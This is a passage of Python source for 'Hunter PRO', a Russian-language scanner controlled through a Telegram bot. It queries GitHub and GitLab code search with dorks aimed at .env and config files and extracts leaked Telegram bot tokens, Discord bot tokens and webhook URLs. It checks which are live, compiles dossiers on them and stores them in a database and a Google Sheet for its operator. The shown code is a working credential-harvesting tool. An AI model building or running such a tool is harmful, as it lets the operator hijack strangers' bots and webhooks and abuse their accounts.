            seen_in_batch.add(candidate)
            found.append({
                "type": platform,
                "token": candidate,
                "repo": repo_full_name,
                "url": html_url,
            })

    return found


def _build_search_query(hunt_mode: str) -> str:
    if hunt_mode == "tg":
        pool = TG_DORKS
    elif hunt_mode == "dc":
        pool = DC_DORKS
    elif hunt_mode == "env":
        pool = CONFIG_DORKS
    else:
        pool = ALL_DORKS

    with state_lock:
        idx = search_state.get("_dork_cursor", 0)
        search_state["_dork_cursor"] = idx + 1

    base = pool[idx % len(pool)]
    return f"{base} {NOISE_FILTERS}"


def _fetch_github_raw_file(item: Dict[str, Any], headers: Dict[str, str]) -> str:
    api_url = item.get("url")
    if not api_url:
        return ""
    try:
        meta_resp = search_session.get(api_url, headers=headers, timeout=(2.0, 4.0))
        if meta_resp.status_code != 200:
            return ""
        meta = meta_resp.json()
        if not isinstance(meta, dict):
            return ""

        content_b64 = meta.get("content")
        if content_b64 and meta.get("encoding") == "base64":
            raw_bytes = base64.b64decode(content_b64)
            return raw_bytes[:120000].decode("utf-8", errors="ignore")

        dl_url = meta.get("download_url")
        if dl_url:
            raw_resp = search_session.get(dl_url, timeout=(2.0, 4.0))
            if raw_resp.status_code == 200:
                return raw_resp.text[:120000]
    except Exception:
        return ""
    return ""


def search_github_dynamic() -> Tuple[List[Dict[str, str]], int]:
    trace("search_github_dynamic: старт")
    if not GITHUB_TOKEN:
        notify_critical_error(
            "github_missing_token",
            "Отсутствует GITHUB_TOKEN",
            "Переменная окружения GITHUB_TOKEN пуста — поиск по GitHub отключён.",
        )
        _sleep_respecting_stop(4)
        return [], 401

    with state_lock:
        hunt_mode = search_state["hunt_mode"]
        cur_status = search_state["status_text"]

    findings: List[Dict[str, str]] = []
    seen_tokens = load_seen_tokens()

    query = _build_search_query(hunt_mode)
    set_status(cur_status, f"GitHub [{HUNT_MODES.get(hunt_mode, hunt_mode)}]: {query}")
    trace(f"GitHub запрос: {query}")

    headers = {
        "Accept": "application/vnd.github.text-match+json",
        "Authorization": f"Bearer {GITHUB_TOKEN}",
        "X-GitHub-Api-Version": "2022-11-28",
    }
    params = {
        "q": query,
        "per_page": 30,
        "page": 1,
        "sort": "indexed",
        "order": "desc",
    }

    t0 = time.time()
    try:
        resp = search_session.get(
            "https://api.github.com/search/code",
            headers=headers,
            params=params,
            timeout=(3.0, 7.0),
        )
        dt = time.time() - t0
        rem = resp.headers.get("X-RateLimit-Remaining")
        reset_hdr = resp.headers.get("X-RateLimit-Reset")
        trace(f"GitHub ответил {resp.status_code} за {dt:.2f}с (remaining={rem}, reset={reset_hdr})")

        if resp.status_code == 401:
            set_status("❌ Ошибка авторизации GitHub Token!")
            notify_critical_error(
                "github_401",
                "Слетел или невалиден GITHUB_TOKEN (HTTP 401)",
                "GitHub API отклонил токен. Обнови GITHUB_TOKEN в переменных окружения.",
            )
            with state_lock:
                search_state["stop_requested"] = True
            return [], 401

        if resp.status_code == 422:
            err_msg = ""
            try:
                err_msg = resp.json().get("message", "")
            except Exception:
                pass
            add_log(f"⚠️ GitHub отклонил запрос (422): {err_msg[:45]}")
            _sleep_respecting_stop(4)
            return [], 422

        if resp.status_code in (403, 429):
            wait_sec = 65
            if reset_hdr and reset_hdr.isdigit():
                calc = int(reset_hdr) - int(time.time()) + 3
                wait_sec = max(15, min(calc, 180))
            set_status(f"⚠️ Лимит GitHub API ({resp.status_code}). Пауза {wait_sec}с")
            add_log(f"⏳ Rate limit GitHub ({resp.status_code}). Жду {wait_sec} сек.")
            _sleep_respecting_stop(wait_sec)
            return [], resp.status_code

        resp.raise_for_status()
        reset_critical_alert("github_401")
        payload = resp.json()
        items = payload.get("items") or [] if isinstance(payload, dict) else []
        total_count = payload.get("total_count", len(items)) if isinstance(payload, dict) else len(items)
        trace(f"GitHub items count: {len(items)} (total_count={total_count})")

        skipped_repos = 0
        raw_reads = 0
        parse_stats = {"matched_raw": 0, "skipped_seen": 0}

        for item in items:
            if not isinstance(item, dict):
                continue
            with state_lock:
                if search_state["stop_requested"]:
                    break

            repo_name = (item.get("repository") or {}).get("full_name") or "unknown/repo"
            if _is_noisy_repo(repo_name):
                skipped_repos += 1
                continue

            html_url = item.get("html_url") or "https://github.com"
            fragments = []
            for m in item.get("text_matches") or []:
                if isinstance(m, dict):
                    frag = m.get("fragment")
                    if frag:
                        fragments.append(str(frag))

            combined = "\n".join(fragments)
            extracted = extract_findings_from_text(
                combined,
                repo_name,
                html_url,
                seen_tokens,
                hunt_mode=hunt_mode,
                stats_out=parse_stats,
            )

            if not extracted and raw_reads < 6:
                raw_reads += 1
                full_text = _fetch_github_raw_file(item, headers)
                if full_text:
                    extracted = extract_findings_from_text(
                        full_text,
                        repo_name,
                        html_url,
                        seen_tokens,
                        hunt_mode=hunt_mode,
                        stats_out=parse_stats,
                    )

            for item_found in extracted:
                append_seen_token(item_found["token"])
                seen_tokens.add(item_found["token"])
                findings.append(item_found)

        add_log(
            f"📦 GitHub файлов: {len(items)} | совп.: {parse_stats['matched_raw']} "
            f"(повтор: {parse_stats['skipped_seen']}, новых: {len(findings)})"
        )

        extra_sleep = 0.0
        if rem is not None and rem.isdigit() and int(rem) <= 2:
            extra_sleep = 8.0
        _sleep_respecting_stop(GITHUB_PACING_SLEEP + extra_sleep)
        trace("search_github_dynamic: конец")
        return findings, 200

    except requests.RequestException as exc:
        add_log(f"⚠️ Сетевая ошибка GitHub: {str(exc)[:40]}")
        _sleep_respecting_stop(5)
        return [], 500
    except Exception as exc:
        traceback.print_exc()
        add_log(f"❌ Ошибка парсинга GitHub: {str(exc)[:40]}")
        _sleep_respecting_stop(5)
        return [], 500


def search_gitlab() -> List[Dict[str, str]]:
    trace("search_gitlab: старт")
    if not GITLAB_TOKEN:
        return []

    with state_lock:
        hunt_mode = search_state["hunt_mode"]
        cur_status = search_state["status_text"]

    if hunt_mode == "tg":
        query = random.choice(["BOT_TOKEN", "TELEGRAM_BOT_TOKEN", "api.telegram.org/bot"])
    elif hunt_mode == "dc":
        query = random.choice(["DISCORD_TOKEN", "discord.com/api/webhooks"])
    else:
        query = random.choice(["BOT_TOKEN", "api.telegram.org/bot", "discord.com/api/webhooks"])

    findings: List[Dict[str, str]] = []
    seen_tokens = load_seen_tokens()
    set_status(cur_status, f"GitLab: {query}")
    trace(f"GitLab запрос: {query}")

    headers = {"PRIVATE-TOKEN": GITLAB_TOKEN}
    params = {"scope": "blobs", "search": query, "per_page": 8}

    try:
        resp = search_session.get(
            "https://gitlab.com/api/v4/search",
            headers=headers,
            params=params,
            timeout=(2.5, 5.0),
        )
        if resp.status_code == 401:
            notify_critical_error(
                "gitlab_401",
                "Слетел или невалиден GITLAB_TOKEN (HTTP 401)",
                "GitLab API вернул 401 Unauthorized. Проверь токен GitLab.",
            )
            return []
        if resp.status_code != 200:
            return []

        reset_critical_alert("gitlab_401")
        blobs = resp.json()
        if not isinstance(blobs, list):
            return []

        for blob in blobs[:5]:
            if not isinstance(blob, dict):
                continue
            with state_lock:
                if search_state["stop_requested"]:
                    break

            project_id = blob.get("project_id")
            file_path = blob.get("path") or blob.get("filename")
            ref = blob.get("ref") or "main"

            if not project_id or not file_path:
                continue

            encoded_path = urllib.parse.quote(str(file_path), safe="")
            raw_url = (
                f"https://gitlab.com/api/v4/projects/{project_id}/repository/files/"
                f"{encoded_path}/raw"
            )
            try:
                raw_resp = search_session.get(
                    raw_url,
                    headers=headers,
                    params={"ref": ref},
                    timeout=(2.0, 3.0),
                )
                if raw_resp.status_code != 200:
                    continue

                content = raw_resp.text[:150000]
                web_url = f"https://gitlab.com/{project_id}/-/blob/{ref}/{file_path}"
                extracted = extract_findings_from_text(
                    content,
                    f"gitlab/{project_id}",
                    web_url,
                    seen_tokens,
                    hunt_mode=hunt_mode,
                )
                for item_found in extracted:
                    append_seen_token(item_found["token"])
                    seen_tokens.add(item_found["token"])
                    findings.append(item_found)
            except Exception:
                continue

    except Exception as exc:
        add_log(f"⚠️ Ошибка GitLab: {str(exc)[:40]}")

    trace("search_gitlab: конец")
    return findings


# =====================================================================
# 9. ГРАФИКИ СТАТИСТИКИ (ЛЕНИВЫЙ ИМПОРТ MATPLOTLIB)
# =====================================================================
def generate_stats_chart() -> io.BytesIO:
    import matplotlib
    matplotlib.use("Agg")
    import matplotlib.pyplot as plt

    snap = get_state_snapshot()
    live_saved = len(load_live_tokens())

    live_count = (
        max(snap["found_live_current"], live_saved)
        if snap["found_live_current"] == 0
        else snap["found_live_current"]
    )
    dead_count = snap["dead_tokens"]
    scam_count = snap["scam_tokens"]

    labels = ["Живые", "Мёртвые", "Скам"]
    sizes = [live_count, dead_count, scam_count]
    colors = ["#00ff88", "#ff4d4d", "#ffb703"]

    if sum(sizes) == 0:
        sizes = [1]
        labels = ["Нет данных"]
        colors = ["#3a3f4b"]

    fig, ax = plt.subplots(figsize=(6, 4), facecolor="#14171f")
    ax.set_facecolor("#14171f")

    ax.pie(
        sizes,
        labels=labels,
        colors=colors,
        autopct="%1.1f%%",
        textprops={"color": "#f0f6fc", "fontweight": "bold", "fontsize": 10},
        startangle=140,
    )
    ax.set_title(
        "Статистика поиска (Hunter PRO)",
        color="#00ff88",
        fontweight="bold",
        fontsize=12,
        pad=12,
    )

    buf = io.BytesIO()
    plt.tight_layout()
    plt.savefig(buf, format="png", facecolor="#14171f", dpi=130)
    buf.seek(0)
    plt.close(fig)
    return buf


# =====================================================================
# 10. FLASK ВЕБ-ДАШБОРД И API УПРАВЛЕНИЯ
# =====================================================================
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="utf-8">
    <title>Hunter PRO Dashboard</title>
    <style>
        body {
            background-color: #0d1117;
            color: #00ff88;
            font-family: 'Courier New', monospace;
            padding: 20px;
            margin: 0;
        }
        .container {
            max-width: 960px;
            margin: 0 auto;
        }
        h1 {
            text-align: center;
            text-shadow: 0 0 10px rgba(0, 255, 136, 0.5);
        }
        .card {
            border: 1px solid #00ff88;
            border-radius: 8px;
            padding: 16px;
            margin-bottom: 20px;
            background: #161b22;
            box-shadow: 0 0 12px rgba(0, 255, 136, 0.12);
        }
        .grid {
            display: flex;
            flex-wrap: wrap;
            gap: 14px;
            margin-bottom: 12px;
        }
        .stat-box {
            flex: 1 1 150px;
            background: #0d1117;
            border: 1px solid #30363d;
            border-radius: 6px;
            padding: 10px;
        }
        .label {
            color: #8b949e;
            font-size: 0.85em;
        }
        .value {
            font-size: 1.25em;
            font-weight: bold;
            margin-top: 4px;
        }
        .log {
            color: #c9d1d9;
            font-size: 0.88em;
            margin-top: 12px;
            line-height: 1.4;
            background: #0d1117;
            padding: 12px;
            border-radius: 6px;
            border: 1px solid #30363d;
            max-height: 360px;
            overflow-y: auto;
        }
        .recent-item {
            padding: 8px 10px;
            border-bottom: 1px solid #21262d;
            color: #e6edf3;
            font-size: 0.88em;
        }
        .recent-item:last-child {
            border-bottom: none;
        }
    </style>
    <script>
        function updateData() {
            fetch('/api/stats')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('time').innerText = data.time;
                    document.getElementById('checked').innerText = data.checked;
                    document.getElementById('found').innerText = data.found + ' / ' + data.limit_label;
                    document.getElementById('db_total').innerText = data.db_total;
                    document.getElementById('hunt_mode').innerText = data.hunt_label;
                    document.getElementById('filter_mode').innerText = data.filter_label;
                    document.getElementById('query').innerText = data.query;
                    document.getElementById('status').innerText = data.status;

                    const logDiv = document.getElementById('logs');
                    logDiv.innerHTML = '';
                    (data.logs || []).forEach(line => {
                        const div = document.createElement('div');
                        div.textContent = '> ' + line;
                        logDiv.appendChild(div);
                    });

                    const recentDiv = document.getElementById('recent');
                    recentDiv.innerHTML = '';
                    const recentList = data.recent_live || [];
                    if (recentList.length === 0) {
                        recentDiv.innerHTML = '<div class="recent-item">Пока нет сохранённых находок</div>';
                    } else {
                        recentList.forEach(item => {
                            const row = document.createElement('div');
                            row.className = 'recent-item';
                            const tag = item.scam ? '[СКАМ/WH]' : '[НОРМ]';
                            row.textContent = `${tag} [${item.type}] @${item.bot} — ${item.token}`;
                            recentDiv.appendChild(row);
                        });
                    }
                })
                .catch(() => {});
        }
        setInterval(updateData, 2000);
        window.onload = updateData;
    </script>
</head>
<body>
    <div class="container">
        <h1>[ HUNTER DASHBOARD PRO ]</h1>
        <div class="card">
            <div class="grid">
                <div class="stat-box">
                    <div class="label">Время работы</div>
                    <div class="value" id="time">00:00:00</div>
                </div>
                <div class="stat-box">
                    <div class="label">Проверено токенов</div>
                    <div class="value" id="checked">0</div>
                </div>
                <div class="stat-box">
                    <div class="label">Найдено за сессию</div>
                    <div class="value" id="found">0 / 5</div>
                </div>
                <div class="stat-box">
                    <div class="label">Всего в базе</div>
                    <div class="value" id="db_total">0</div>
                </div>
                <div class="stat-box">
                    <div class="label">Режим охоты</div>
                    <div class="value" id="hunt_mode">Всё подряд</div>
                </div>
                <div class="stat-box">
                    <div class="label">Фильтр сессии</div>
                    <div class="value" id="filter_mode">Все живые</div>
                </div>
            </div>
            <p><strong>Запрос:</strong> <span id="query">...</span></p>
            <p><strong>Статус:</strong> <span id="status">...</span></p>
            <div class="log" id="logs"></div>
        </div>

        <div class="card">
            <h3 style="margin-top:0;">Последние находки в базе</h3>
            <div id="recent"></div>
        </div>
    </div>
</body>
</html>
"""


@app.route("/")
def home():
    return render_template_string(HTML_TEMPLATE)


@app.route("/favicon.ico")
def favicon():
    return "", 204


@app.route("/health")
def health():
    return jsonify({"status": "ok", "timestamp": now_kyiv().isoformat()}), 200


@app.route("/api/stats")
def api_stats():
    snap = get_state_snapshot()
    live_all = load_live_tokens()
    limit_val = snap["limit_live"]
    limit_label = "∞" if limit_val >= 999 else str(limit_val)
    filter_label = FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"])
    hunt_label = HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"])

    return jsonify({
        "time": snap["time"],
        "checked": snap["checked_tokens"],
        "found": snap["found_live_current"],
        "limit": limit_val,
        "limit_label": limit_label,
        "hunt_mode": snap["hunt_mode"],
        "hunt_label": hunt_label,
        "filter_mode": snap["filter_mode"],
        "filter_label": filter_label,
        "db_total": len(live_all),
        "query": snap["current_query"],
        "status": snap["status_text"],
        "logs": snap["logs"],
        "recent_live": list(reversed(live_all[-10:])),
    })


@app.route("/api/stop", methods=["POST"])
def api_stop():
    with state_lock:
        search_state["stop_requested"] = True
        search_state["status_text"] = "Остановлено через API"
    add_log("🛑 Получена команда остановки через веб-API")
    return jsonify({"ok": True, "status": "stopping"}), 200


# =====================================================================
# 11. ТЕЛЕГРАМ-БОТ: КЛАВИАТУРЫ, КОМАНДЫ И ОБРАБОТЧИКИ
# =====================================================================
def get_main_menu() -> types.ReplyKeyboardMarkup:
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        "🚀 Начать поиск",
        "🛑 Остановить",
        "🎯 Охота",
        "🧪 Проверка токена",
        "🎛 Фильтр сессии",
        "⚙️ Настройки",
        "🗂 База и Экспорт",
    )
    return markup


def get_progress_buttons() -> types.InlineKeyboardMarkup:
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("📊 График", callback_data="show_chart"),
        types.InlineKeyboardButton("🏆 Топ-5", callback_data="show_top5"),
        types.InlineKeyboardButton("🎯 Охота", callback_data="quick_hunt"),
        types.InlineKeyboardButton("🎛 Фильтр", callback_data="quick_filter"),
        types.InlineKeyboardButton("🔄 Обновить", callback_data="force_update"),
        types.InlineKeyboardButton("🛑 Стоп", callback_data="stop_search_btn"),
    )
    return markup


def get_hunt_keyboard() -> types.InlineKeyboardMarkup:
    snap = get_state_snapshot()
    cur = snap["hunt_mode"]

    def mark(mode_key: str, title: str) -> str:
        return f"✅ {title}" if cur == mode_key else title

    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton(mark("all", "Всё подряд (TG + DC + Webhooks)"), callback_data="sethunt_all"),
        types.InlineKeyboardButton(mark("tg", "Только Telegram-боты"), callback_data="sethunt_tg"),
        types.InlineKeyboardButton(mark("dc", "Только Discord-боты и Webhooks"), callback_data="sethunt_dc"),
        types.InlineKeyboardButton(mark("env", "Фокус на .env и конфиги"), callback_data="sethunt_env"),
    )
    return markup


def _build_hunt_menu_text() -> str:
    snap = get_state_snapshot()
    cur_label = HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"])
    return (
        f"🎯 <b>Режим охоты</b>\n\n"
        f"Текущая цель: <code>{html.escape(cur_label)}</code>\n\n"
        f"<i>Определяет, какие поисковые запросы и фильтры файлов отправлять в GitHub и GitLab. Можно менять даже на лету.</i>"
    )


def get_filter_keyboard() -> types.InlineKeyboardMarkup:
    snap = get_state_snapshot()
    cur = snap["filter_mode"]

    def mark(mode_key: str, title: str) -> str:
        return f"✅ {title}" if cur == mode_key else title

    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton(mark("all", "Все живые (в чат + в таблицу)"), callback_data="setfilter_all"),
        types.InlineKeyboardButton(mark("no_scam", "Только не-скам (без скам-ботов и webhook)"), callback_data="setfilter_no_scam"),
        types.InlineKeyboardButton(mark("tg_only", "Только Telegram-боты"), callback_data="setfilter_tg_only"),
    )
    return markup


def _build_filter_menu_text() -> str:
    snap = get_state_snapshot()
    cur_label = FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"])
    return (
        f"🎛 <b>Фильтр находок во время поиска</b>\n\n"
        f"Текущий режим: <code>{html.escape(cur_label)}</code>\n"
        f"Пропущено фильтром за сессию: <code>{snap['skipped_by_filter']}</code>\n\n"
        f"<i>Режим можно менять прямо во время активного поиска — он применится на лету к новым находкам (в чат и в Google Таблицу).</i>"
    )


@bot.message_handler(commands=["start"])
def send_welcome(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    clean_id = _extract_spreadsheet_id(SPREADSHEET_ID)
    has_creds = bool(GOOGLE_CREDS_B64 or GOOGLE_CREDS_JSON_RAW)
    if not clean_id or not has_creds:
        sheets_status = "не заданы переменные"
    elif _cached_worksheet is not None:
        sheets_status = f"подключена ({_cached_worksheet.title})"
    elif _sheets_last_error:
        sheets_status = f"ошибка: {_sheets_last_error[:35]}"
    else:
        sheets_status = "готова к подключению"

    snap = get_state_snapshot()
    cur_filter = FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"])
    cur_hunt = HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"])

    welcome_text = (
        "👋 <b>Пульт Hunter PRO v9.3</b>\n"
        "Сканер токенов и вебхуков с рабочим Google Sheets, досье, режимами охоты и экспортом.\n\n"
        f"☁️ Google Таблица: <code>{html.escape(sheets_status)}</code>\n"
        f"🎯 Охота: <code>{html.escape(cur_hunt)}</code>\n"
        f"🎛 Фильтр сессии: <code>{html.escape(cur_filter)}</code>\n"
        f"🗂 Записей в базе: <code>{len(load_live_tokens())}</code>\n\n"
        "<b>Команды:</b>\n"
        "/check &lt;токен или webhook&gt; — ручная проверка\n"
        "/sheets — проверить и записать тест в Google Таблицу\n"
        "/hunt — выбрать режим охоты\n"
        "/filter — переключить фильтр сессии\n"
        "/status — быстрый статус"
    )
    bot.send_message(
        message.chat.id,
        welcome_text,
        reply_markup=get_main_menu(),
        parse_mode="HTML",
    )


@bot.message_handler(commands=["sheets"])
def cmd_test_sheets(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    wait_msg = bot.send_message(message.chat.id, "⏳ <i>Проверяю связь с Google Таблицей...</i>", parse_mode="HTML")

    def _worker():
        res_html = test_google_sheets_connection()
        try:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=wait_msg.message_id,
                text=res_html,
                parse_mode="HTML",
            )
        except Exception:
            bot.send_message(message.chat.id, res_html, parse_mode="HTML")

    threading.Thread(target=_worker, name="SheetsTest", daemon=True).start()


@bot.message_handler(commands=["status"])
def cmd_status(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    snap = get_state_snapshot()
    cur_filter = FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"])
    cur_hunt = HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"])
    limit_str = "∞" if snap["limit_live"] >= 999 else str(snap["limit_live"])
    running_str = "Активен" if snap["is_searching"] else "Остановлен"

    if _cached_worksheet is not None:
        sh_info = f"Подключена ({_cached_worksheet.title})"
    elif _sheets_last_error:
        sh_info = f"Ошибка: {_sheets_last_error[:40]}"
    else:
        sh_info = "Не инициализирована"

    text = (
        f"📡 <b>Статус Hunter PRO</b>\n\n"
        f"• Состояние: <code>{html.escape(running_str)}</code>\n"
        f"• Статус задачи: <code>{html.escape(snap['status_text'])}</code>\n"
        f"• Google Таблица: <code>{html.escape(sh_info)}</code>\n"
        f"• Охота: <code>{html.escape(cur_hunt)}</code>\n"
        f"• Время: <code>{html.escape(snap['time'])}</code>\n"
        f"• Проверено: <code>{snap['checked_tokens']}</code>\n"
        f"• Живых за сессию: <code>{snap['found_live_current']} / {limit_str}</code>\n"
        f"• Пропущено фильтром: <code>{snap['skipped_by_filter']}</code>\n"
        f"• Фильтр: <code>{html.escape(cur_filter)}</code>\n"
        f"• Записей в базе: <code>{len(load_live_tokens())}</code>"
    )
    bot.send_message(message.chat.id, text, parse_mode="HTML")


@bot.message_handler(commands=["hunt"])
@bot.message_handler(func=lambda m: m.text == "🎯 Охота")
def show_hunt_menu(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    bot.send_message(
        message.chat.id,
        _build_hunt_menu_text(),
        reply_markup=get_hunt_keyboard(),
        parse_mode="HTML",
    )


@bot.callback_query_handler(func=lambda call: call.data == "quick_hunt")
def cb_quick_hunt(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    bot.answer_callback_query(call.id)
    if chat_id:
        bot.send_message(
            chat_id,
            _build_hunt_menu_text(),
            reply_markup=get_hunt_keyboard(),
            parse_mode="HTML",
        )


@bot.callback_query_handler(func=lambda call: call.data.startswith("sethunt_"))
def cb_set_hunt(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    mode_key = call.data.split("_", 1)[1]
    if mode_key not in HUNT_MODES:
        bot.answer_callback_query(call.id, "Неизвестный режим охоты")
        return

    with state_lock:
        search_state["hunt_mode"] = mode_key

    label = HUNT_MODES[mode_key]
    add_log(f"🎯 Выбран режим охоты: {label}")
    bot.answer_callback_query(call.id, f"Охота: {label}")

    if call.message:
        try:
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text=_build_hunt_menu_text(),
                reply_markup=get_hunt_keyboard(),
                parse_mode="HTML",
            )
        except Exception:
            pass


@bot.message_handler(commands=["filter"])
@bot.message_handler(func=lambda m: m.text == "🎛 Фильтр сессии")
def show_filter_menu(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    bot.send_message(
        message.chat.id,
        _build_filter_menu_text(),
        reply_markup=get_filter_keyboard(),
        parse_mode="HTML",
    )


@bot.callback_query_handler(func=lambda call: call.data == "quick_filter")
def cb_quick_filter(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    bot.answer_callback_query(call.id)
    if chat_id:
        bot.send_message(
            chat_id,
            _build_filter_menu_text(),
            reply_markup=get_filter_keyboard(),
            parse_mode="HTML",
        )


@bot.callback_query_handler(func=lambda call: call.data.startswith("setfilter_"))
def cb_set_filter(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    mode_key = call.data.split("_", 1)[1]
    if mode_key not in FILTER_MODES:
        bot.answer_callback_query(call.id, "Неизвестный фильтр")
        return

    with state_lock:
        search_state["filter_mode"] = mode_key

    label = FILTER_MODES[mode_key]
    add_log(f"🎛 Переключён фильтр сессии: {label}")
    bot.answer_callback_query(call.id, f"Фильтр: {label}")

    if call.message:
        try:
            bot.edit_message_text(
                chat_id=call.message.chat.id,
                message_id=call.message.message_id,
                text=_build_filter_menu_text(),
                reply_markup=get_filter_keyboard(),
                parse_mode="HTML",
            )
        except Exception:
            pass


# --- РУЧНАЯ ПРОВЕРКА ---
@bot.message_handler(commands=["check"])
def cmd_check(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    raw_text = message.text or ""
    parts = raw_text.split(maxsplit=1)
    if len(parts) == 2 and parts[1].strip():
        _run_manual_check_and_reply(message.chat.id, parts[1].strip())
        return

    if user_id is not None:
        with state_lock:
            awaiting_manual_check[user_id] = time.time() + 120

    bot.send_message(
        message.chat.id,
        "🧪 <b>Ручная проверка</b>\n\n"
        "Отправь следующим сообщением Telegram-токен, Discord Bot Token или ссылку на Discord Webhook (в течение 2 минут).",
        parse_mode="HTML",
    )


@bot.message_handler(func=lambda m: m.text == "🧪 Проверка токена")
def btn_manual_check(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    if user_id is not None:
        with state_lock:
            awaiting_manual_check[user_id] = time.time() + 120

    bot.send_message(
        message.chat.id,
        "🧪 <b>Ручная проверка токена или webhook</b>\n\n"
        "Скинь сюда ключ или ссылку <code>https://discord.com/api/webhooks/...</code> — проверю статус, скам-признаки и соберу досье (вкл. webhook TG-бота).",
        parse_mode="HTML",
    )


def _run_manual_check_and_reply(chat_id: int, target_str: str) -> None:
    wait_msg = bot.send_message(chat_id, "⏳ <i>Проверяю цель и собираю досье...</i>", parse_mode="HTML")

    def _worker():
        report_html, token_info = manual_check_target(target_str)
        if token_info is not None:
            markup = types.InlineKeyboardMarkup()
            markup.add(
                types.InlineKeyboardButton("💾 Сохранить в базу и Таблицу", callback_data="save_manual_last")
            )
            with state_lock:
                search_state["_last_manual_token"] = token_info
            try:
                bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=wait_msg.message_id,
                    text=report_html,
                    parse_mode="HTML",
                    reply_markup=markup,
                    disable_web_page_preview=True,
                )
            except Exception:
                bot.send_message(
                    chat_id,
                    report_html,
                    parse_mode="HTML",
                    reply_markup=markup,
                    disable_web_page_preview=True,
                )
        else:
            try:
                bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=wait_msg.message_id,
                    text=report_html,
                    parse_mode="HTML",
                    disable_web_page_preview=True,
                )
            except Exception:
                bot.send_message(
                    chat_id,
                    report_html,
                    parse_mode="HTML",
                    disable_web_page_preview=True,
                )

    threading.Thread(target=_worker, name="ManualCheck", daemon=True).start()


@bot.callback_query_handler(func=lambda call: call.data == "save_manual_last")
def cb_save_manual_last(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

    with state_lock:
        last_item = search_state.get("_last_manual_token")

    if not last_item:
        bot.answer_callback_query(call.id, "Данные проверки устарели.")
        return

    save_live_token(last_item, sync_sheets=False)
    sheets_ok, sheets_msg = save_to_google_sheets(last_item)
    if sheets_ok:
        add_log(f"💾 Ручная находка сохранена в базу и Таблицу: {last_item.get('bot')}")
        bot.answer_callback_query(call.id, "✅ Сохранено в базу и в Google Таблицу!", show_alert=True)
    else:
        add_log(f"⚠️ В базу сохранено, но в Таблицу не записалось: {sheets_msg}")
        bot.answer_callback_query(
            call.id,
            f"⚠️ В локальную базу сохранено, но Таблица выдала ошибку: {sheets_msg[:120]}",
            show_alert=True,
        )


# --- НАСТРОЙКИ И ОСТАНОВКА ---
@bot.message_handler(func=lambda m: m.text == "⚙️ Настройки")
def show_settings(message: types.Message):
    user_id = message.from_user.id if message.from_user else None
    if not is_admin(message.chat.id, user_id):
        return

    snap = get_state_snapshot()
    current_limit = snap["limit_live"]
    limit_label = "Без лимита" if current_limit >= 999 else str(current_limit)
    cur_filter = FILTER_MODES.get(snap["filter_mode"], snap["filter_mode"])
    cur_hunt = HUNT_MODES.get(snap["hunt_mode"], snap["hunt_mode"])

    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("1", callback_data="limit_1"),
        types.InlineKeyboardButton("5", callback_data="limit_5"),
        types.InlineKeyboardButton("10", callback_data="limit_10"),
        types.InlineKeyboardButton("∞", callback_data="limit_999"),
        types.InlineKeyboardButton("☁️ Тест Google Таблицы", callback_data="test_sheets_btn"),
    )
    bot.send_message(
        message.chat.id,
        f"⚙️ <b>Настройки поиска</b>\n\n"
        f"• Лимит живых находок: <code>{html.escape(limit_label)}</code>\n"
        f"• Режим охоты: <code>{html.escape(cur_hunt)}</code>\n"
        f"• Фильтр сессии: <code>{html.escape(cur_filter)}</code>",
        reply_markup=markup,
        parse_mode="HTML",
    )


@bot.callback_query_handler(func=lambda call: call.data == "test_sheets_btn")
def cb_test_sheets_btn(call: types.CallbackQuery):
    chat_id = call.message.chat.id if call.message else None
    user_id = call.from_user.id if call.from_user else None
    if not is_admin(chat_id, user_id):
        bot.answer_callback_query(call.id, "Доступ запрещён", show_alert=True)
        return

